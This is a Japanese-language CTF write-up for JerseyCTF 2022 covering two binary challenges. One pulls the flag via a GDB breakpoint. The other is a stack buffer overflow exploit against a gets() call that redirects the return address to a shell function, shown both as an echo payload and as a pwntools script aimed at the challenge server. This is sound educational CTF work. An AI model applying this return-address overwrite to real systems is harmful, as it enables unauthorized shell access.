# 大会情報
- [jerseyctf2](https://ctftime.org/event/1590/)
- 2022/4/9  - 2022/4/10
- 形式: Online / Jeopardy

各見出しは下記ルールで記載する。
> [Challenge category] challenge name (score point)

# [bin]misdirection(250 pt)
>-   Where'd the flag go?
  Hint
  -  There are many ways to solve this challenge, some of which are much easier than others.
https://github.com/njitacm/jerseyctf-2022-challenges/tree/main/bin/misdirection

GDBでmain関数のアセンブリを見ると、
+76のところでeaxが0x24になるまでループしている。

+53時点でecxに先頭から１文字づつフラグが入っていたため、
main+53にブレイクポイントを貼って、一文字づつecxに格納されている文字列を確認することで、
フラグを取得できる。

```
$ gdb misdirection

> b *main+53
> run
> c
```

![[Pasted image 20220410133517.png]]


# [bin]going-over(? pt)
>-   My friends said they were going on a trip but I think they ran into some trouble... nc 0.cloud.chals.io 10197
>-   They sent me these two files before we lost contact ([src.c](https://github.com/njitacm/jerseyctf-2022-challenges/blob/main/bin/going-over/challenge/files/src.c) and [going-over](https://github.com/njitacm/jerseyctf-2022-challenges/blob/main/bin/going-over/challenge/going-over))
>Hint
>-   If only there were a way to find the exact location of the ledge... like if the ledge had an address or something
https://github.com/njitacm/jerseyctf-2022-challenges/tree/main/bin/going-over

バッファーバーフローがあるソースコードが提供される。
gets()を介して、リターンアドレスを書き換えることで、
シェルを呼び出す関数（grab_ledge()）を呼び出す問題となっている。

[Seccon beginers 2022 [pwnable]BeginnersBof(84pt)](https://qiita.com/meruneru/items/2902993aa96946c22304#pwnablebeginnersbof84pt)とほぼ同じ問題なので、左記も参考になる。

```
gdb-peda$ pdisass grab_ledge
Dump of assembler code for function grab_ledge:
   0x00000000004011b6 <+0>:     endbr64 
   0x00000000004011ba <+4>:     push   rbp
```
grab_ledge()の先頭アドレスは0x00000000004011b6とわかる。

```abcdefghijklmnopqrstuvwxyz0123456789```を標準入力して、何バイトからリターンアドレスを書けばよいか見つける。

下記図のSaved Frame pointerは、レジスタでいうところのRBPに当たる。
つまり、RBPレジスタの次のレジスタに呼び出したい関数のリターンアドレスを書き換えればよい。

![[Pasted image 20220410163809.png]]
[引用元：A painter and a black cat](https://raintrees.net/projects/a-painter-and-a-black-cat/wiki/CTF_Pwn#vDSO-%E4%BB%AE%E6%83%B3-ELF-%E5%8B%95%E7%9A%84%E5%85%B1%E6%9C%89%E3%82%AA%E3%83%96%E3%82%B8%E3%82%A7%E3%82%AF%E3%83%88%E3%81%AE%E6%A6%82%E8%A6%81)


```
(gdb) run <<< $(echo -ne "abcdefghijklmnopqrstuvwxyz0123456789")
```

RBPはmnopqrstが格納されていることがわかるので、
その次の8バイト分にリターンアドレスが格納されていることになる。

![[Pasted image 20220410164553.png]]

grab_ledge()の先頭アドレスをリトルエンディアンで入力してあげればOK。
0x00000000004011b6 = \xb6\x11\x40\x00\x00\x00\x00\x00
```
$ run <<< $(echo -ne "abcdefghijklmnopqrst\xb6\x11\x40\x00\x00\x00\x00\x00")
```

pythonでも解ける。

```python
from pwn import *

def exploit(p, binf):
    flag_symbols = binf.symbols['grab_ledge'] + 1
    log.info("flag symbols: {}".format(hex(flag_symbols)))

    offset = 20 
    payload = b"A" * offset
    payload += pack(flag_symbols)

    log.info("payload: {}".format(payload))
    p.sendlineafter("it!!!", payload)

def main():
    context(arch="amd64", os="linux")

    if args["REMOTE"]:
        p = remote("0.cloud.chals.io", 10197)
    else:
        p = process("./going-over")
    
    binf = ELF("./going-over")
    exploit(p, binf)
    p.interactive()

if __name__ == "__main__":
    main()```



# [crypto]
# [forensics]
# [web]

